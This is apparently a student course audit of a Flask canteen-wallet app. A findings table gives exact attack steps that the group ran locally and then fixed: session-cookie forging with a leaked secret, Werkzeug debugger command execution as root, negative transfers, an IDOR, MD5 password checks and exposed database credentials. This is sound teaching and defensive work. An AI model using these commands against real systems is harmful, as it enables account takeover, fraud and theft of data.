# Audit of CanteenCard

## Group

| Name | GitHub login |
|---|---|
| 吕松原 (Noah) | NoahLightryyy |
| 虞盎然 (Terry) |  |
| 张方煜辰 (Gaston) | GastonRicheal |

## Findings

One row per flaw. Every row needs an attack that **you ran yourself** on your own laptop.

| # | Flaw | Where (file and function, or URL) | How to attack (exact steps or command) | What the attacker gets | Severity | Fixed? (commit) |
|---|---|---|---|---|---|---|
| B1 | Top-up has no role check: any student can add money | `web/app.py`, `topup()` (line 321). It calls `login_required()` with no role, so any logged-in user passes. | Log in as `alice`/`alicepw`. In the browser console run: `fetch('/topup',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:'username=alice&amount=500'})`. Reload the wallet. | A student mints money for any card. alice's balance went 20.00 -> 520.00. | Critical | `84ec90b` |
| B2 | Transfer does not check the amount sign or the balance | `web/app.py`, `transfer()` (line 219). No check that amount > 0, and no balance check. | Log in as `alice`. On the wallet page send a transfer to `bob` with amount `-100`. The code does `alice - (-100)` and `bob + (-100)`. | Steal money from any student. alice went up by 100, bob went to -87.50. | Critical | `a8db6a3` |
| B3 | Receipt API has no ownership check (IDOR) | `web/app.py`, `api_receipt()` (line 268). It selects by id only, never checks from_id/to_id is the caller. | Log in as `alice`. Open `http://localhost:8081/api/receipt/8` (or any id). | Read anyone's receipts: amount, sender, receiver and private message. | Medium | `96d3561` |
| C1 | The session cookie is signed with a secret written in the repository | `web/app.py`, `SECRET_KEY` (line 33); `docker-compose.yml` set the same value (`dev-session-key`). | Read `SECRET_KEY` in `docker-compose.yml`, then sign a cookie for the admin: `python -c 'from flask import Flask; from flask.sessions import SecureCookieSessionInterface as S; a=Flask("x"); a.secret_key="dev-session-key"; print(S().get_signing_serializer(a).dumps({"user_id":1,"username":"admin","role":"admin"}))'`. Then `curl -H "Cookie: session=<cookie>" http://localhost:8081/admin`. | Full admin with no password: every user and balance, create or delete accounts, both admin tools. We created a new admin account and logged in with it. | Critical | `bc08ce3` |
| C2 | Passwords are stored as unsalted MD5 | `web/app.py`, `hash_password()` (line 72); the seed rows in `db/init.sql`. | Read the hashes (`SELECT username, password FROM users`, or `db/init.sql`), then crack offline: `python -c 'import hashlib; print(hashlib.md5(b"alicepw").hexdigest())'` gives `15da1f78ad7d474862865bab1aab4d51`, the stored hash of alice. | Every plaintext password, so every account. MD5 is fast and has no salt: one rainbow table covers all 15 rows, and 3 rows fell in under a millisecond. | High | `8e44760` |
| C3 | The database is published on every interface, with the password in the repository | `docker-compose.yml`, `db` service: `ports: - "5433:5432"` plus `POSTGRES_PASSWORD: canteen_pg_pw_2025`. | From another machine on the network: `PGPASSWORD=canteen_pg_pw_2025 psql -h <host-ip> -p 5433 -U canteencard -d canteencard`, then `SELECT * FROM users;` and `UPDATE users SET balance=999999.99 WHERE username='alice';`. | The whole database, without the app: every hash and balance, and write access to the money. alice's wallet page showed 999999.99. | High | `e0aa18b` |
| C4 | Debug mode is on: the Werkzeug debugger answers every error | `web/app.py`, `if __name__ == "__main__"` (line 413): `app.run(..., debug=True)` on `0.0.0.0`. | Cause an uncaught error, e.g. `POST /admin/users` with `action=create&username=alice` (duplicate name). The 500 page is the debugger: traceback, source, `SECRET`, and `/console`. The PIN comes from the image facts (user root, `/usr/local/lib/python3.11/site-packages/flask/app.py`, machine id, container MAC), then `GET /console?__debugger__=yes&cmd=pinauth&s=<SECRET>&pin=<pin>` and `cmd=__import__("os").popen("id").read()`. | Source code, paths, and a shell in the container as root: we got `uid=0(root)` and read `/app/config.env`. | Critical | `7eeb260` |
| C5 | The container runs as root and everything it uses is world-writable | `web/Dockerfile` (no `USER`; `/app/config.env` 0666 with the DB password; 0777 log and backup folders) and `docker-compose.yml` (`.:/project` mounted read-write). | `docker compose exec web id` -> root. `ls -l /app/config.env` -> `-rw-rw-rw-`, and it holds `DB_PASSWORD=canteen_pg_pw_2025`. Any command execution in the app (see C4) is root, and `/project` is the host checkout. | Root in the container, the database password, a writable log and balances backup (hide traces), and write access to the host source (persistence). | High | `6649ada` |
| C6 | A `.env` with the admin and database passwords is still in the git history | `.env` added in `4b89c81`, deleted in `fbf6815`. The file is gone from the checkout, not from the history. | `git show 4b89c81:.env` -> `POSTGRES_PASSWORD=canteen_pg_pw_2025` and `ADMIN_PASSWORD=Tr4y-Of-N00dles-2026`. Log in as `admin` with that password: `/admin` opens. | The admin account of the web app and the database password. A commit that deletes a secret does not remove it: everybody who cloned the repository still has it. | Critical | `371ce80` |
| C7 | A dependency has a known advisory | `web/requirements.txt`: `Flask==3.0.3`. | `pip-audit -r web/requirements.txt` -> `PYSEC-2026-2151` / `CVE-2026-27205` / `GHSA-68rp-wp8r-4726`, fixed in 3.1.3. | Some session reads do not set `Vary: Cookie`, so a caching proxy can hand one user's page to another. | Low | `d4c0713` |

### C fix notes

- `db/init.sql` only runs when the data volume is empty, so a database created before C2 and C6 keeps the old hashes: run `docker compose down -v` then `docker compose up --build` to load the new seed.
- C6 rotates the admin password (shared with the team outside git). The database password in `docker-compose.yml` is unchanged because the course tooling uses it; C3 removes the network exposure, and in a real deployment it would be rotated and moved to `.env` together with a history purge (`git filter-repo` or BFG).
- The seed passwords of the students are unchanged (`alice`/`alicepw`). The two cashier accounts, whose plaintext was never in the repository, are now `cashierwupw` and `cashierdiazpw`.

## The most severe flaw

The worst flaw is C1: the session cookie is signed with `dev-session-key`, a value written in `docker-compose.yml` and in `app.py`. Anybody who can read the repository can sign a cookie that says `{"user_id":1,"role":"admin"}` and is the administrator: no password, no exploit, one command, and the wallet page even hands out the API token. We removed the default secret (the key comes from the environment, and `app.py` generates a random one when it is empty), so the same cookie now gets a 302 to `/login`.
